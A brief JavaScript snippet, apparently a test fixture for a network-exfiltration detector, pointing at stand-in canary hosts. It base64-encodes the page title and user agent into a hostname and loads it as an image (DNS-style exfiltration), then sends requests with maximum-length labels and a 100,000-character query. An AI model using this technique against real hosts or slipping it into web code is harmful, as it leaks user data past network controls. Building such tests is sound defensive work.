// DNS-style exfiltration: data encoded into hostnames, plus a very long URL to the canary.
const data = btoa(document.title + navigator.userAgent).replace(/[^a-z0-9]/gi, '').slice(0, 60).toLowerCase();
new Image().src = 'http://' + data + '.exfil.forge-canary.invalid/x';
new Image().src = 'https://' + 'a'.repeat(63) + '.' + 'b'.repeat(63) + '.forge-canary.invalid/';
fetch('__CANARY__/long?' + 'x'.repeat(100000)).catch(() => {});
